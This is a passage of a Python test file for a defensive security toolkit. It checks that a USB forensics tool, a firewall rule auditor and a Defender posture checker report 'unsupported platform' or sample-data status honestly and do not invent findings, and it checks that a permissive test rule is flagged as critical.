    demo = execute_usb_storage_forensics(include_sample_fallback=True)
    assert demo["status"] == "sample_data"
    assert demo["is_sample_data"] is True
    assert demo["data_available"] is False
    assert "not evidence" in demo["reason"]


def test_usb_forensics_cli_exit_codes(monkeypatch, capsys):
    import platform

    from blue_team_defense.tools.usb_storage_forensics import main as usb_main

    monkeypatch.setattr(platform, "system", lambda: "Linux")
    assert usb_main([]) == 2
    assert "No USB device history" in capsys.readouterr().err


def test_firewall_auditor_non_windows_never_fabricates_critical_rules(monkeypatch, capsys):
    """On non-Windows hosts firewall auditor must report unsupported_platform and never CRITICAL fake rules."""
    import platform

    from blue_team_defense.tools.firewall_rule_auditor import main as fw_main
    from blue_team_defense.tools.defender_posture_checker import main as dpc_main

    monkeypatch.setattr(platform, "system", lambda: "Linux")
    res = execute_firewall_rule_auditor()
    assert res["status"] == "unsupported_platform"
    assert res["rules_available"] is False
    assert res["rule_source"] == "unavailable"
    assert res["highest_severity"] == "UNKNOWN"
    assert res["total_rules_audited"] == 0
    assert res["permissive_rules"] == []
    assert fw_main([]) == 2
    assert "No firewall rules were audited" in capsys.readouterr().err

    dpc_res = execute_defender_posture_checker()
    assert dpc_res["status"] == "unsupported_platform"
    assert dpc_res["posture_grade"] == "UNAVAILABLE"
    assert dpc_main([]) == 2

    override_res = execute_firewall_rule_auditor(
        rules_override=[
            {"Rule Name": "Permissive Test", "Direction": "In", "Action": "Allow", "Enabled": "Yes", "LocalPort": "Any", "RemoteIP": "Any"}
        ]
    )
    assert override_res["status"] == "success"
    assert override_res["highest_severity"] == "CRITICAL"

